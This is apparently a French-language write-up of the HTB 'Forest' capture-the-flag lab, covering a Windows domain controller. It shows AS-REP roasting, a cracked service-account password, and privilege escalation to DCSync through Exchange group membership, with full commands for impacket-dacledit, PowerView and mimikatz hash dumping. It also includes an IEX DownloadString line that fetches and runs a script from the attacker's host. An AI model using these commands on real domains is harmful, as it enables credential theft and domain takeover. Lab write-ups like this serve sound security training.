Forest est une machine virtuelle Windows simplifiée qui fait office de contrôleur de domaine (DC) pour un domaine sur lequel Exchange Server est installé. Ce contrôleur de domaine autorise les connexions LDAP anonymes, utilisées pour énumérer les objets du domaine. Le mot de passe d'un compte de service dont la pré-authentification Kerberos est désactivée peut être compromis pour obtenir un accès non autorisé.Le compte de service est membre du groupe Opérateurs de comptes, ce qui permet d'ajouter des utilisateurs à des groupes Exchange privilégiés. Cette appartenance est exploitée pour obtenir les privilèges DCSync sur le domaine et extraire les hachages NTLM, compromettant ainsi le système.

## Nmap

```powershell
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec?
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds  Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  tcpwrapped
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  tcpwrapped
49665/tcp open  unknown
49666/tcp open  tcpwrapped
49667/tcp open  unknown
49680/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49681/tcp open  tcpwrapped
49685/tcp open  tcpwrapped
49700/tcp open  tcpwrapped
49861/tcp open  tcpwrapped
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-07-06T22:28:07
|_  start_date: 2026-07-06T22:14:11
|_clock-skew: mean: 3h36m51s, deviation: 4h57m05s, median: 6m46s
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   NetBIOS computer name: FOREST\x00
|   Workgroup: HTB\x00
|_  System time: 2026-07-06T15:28:14-07:00

NSE: Script Post-scanning.
Initiating NSE at 23:22
Completed NSE at 23:22, 0.00s elapsed
Initiating NSE at 23:22
Completed NSE at 23:22, 0.00s elapsed
Initiating NSE at 23:22
Completed NSE at 23:22, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 365.26 seconds
           Raw packets sent: 207337 (9.123MB) | Rcvd: 64159 (2.567MB)

```

Domaine:htb.local

FQDN:

### Port

```powershell
445#smb
135#rpc
389#ldap
5985#winrm
```

## smb

![](images/image-186.png)

- Access denied

### rpc

- Pour énumérer les users du domaine

![](images/image-187.png)

- Vérifions si les users sont valide sur le dc avec kerbrute

![](images/image-188.png)

- Testons du ASRepRoasting sur ces différents users

![](images/image-189.png)

- svc-alfresco est vulnérable à cette attaque, on récupère son hash puis on le craque offline

![](images/image-190.png)

- on a donc le compte **svc-alfresco: s3rvice**
- On tente un Evil WinRM sur le compte

![](images/image-191.png)

- On tombe sur le flag users. 
- En explorant le bloodhound, ce users est membre d’un groupe qui dispose d’un génrericall sur le compte “Exchange Windows Permissions”
- On va donc s’ajouter dans ce groupe et faire une élévation de privilège

```powershell
net rpc group addmem "Exchange Windows Permissions" "svc-alfresco" -U "htb.local"/"svc-alfresco"%"s3rvice" -S "10.129.15.193"
```

- Attribution directe du droit DCSync via

```powershell
impacket-dacledit -action 'write' -rights 'DCSync' -principal 'svc-alfresco' -target-dn 'DC=HTB,DC=LOCAL' 'htb.local/svc-alfresco':'s3rvice'
```

- Seach les privilège

![](images/image-192.png)

- Capable d’ajouter des machines sur le domain alors ajoutons nous

![](images/image-193.png)

- d

![](images/image-194.png)

- Accorder les droits de DCSync Right

```powershell
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" -PrincipalIdentity svc-alfresco -Rights DCSync
```

![](images/image-195.png)

- download mimikatz sur la cibe puis exécuter pour extraire les secret ( hash de l’admin)

```powershell
.\mimikatz.exe "privilege::debug" "lsadump::dcsync /domain:HTB.LOCAL /user:administrator" "exit"
```

- 



```powershell
#
python3 -m http.server 80
#
IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.29/PowerView.ps1')

#
Get-Command Add-DomainObjectAcl
#ou 
*Evil-WinRM* PS> upload /chemin/vers/PowerView.ps1 C:\Users\svc-alfresco\Desktop\PowerView.ps1
#
Import-Module C:\Users\svc-alfresco\Desktop\PowerView.ps1

```

![](images/image-196.png)

![](images/image-197.png)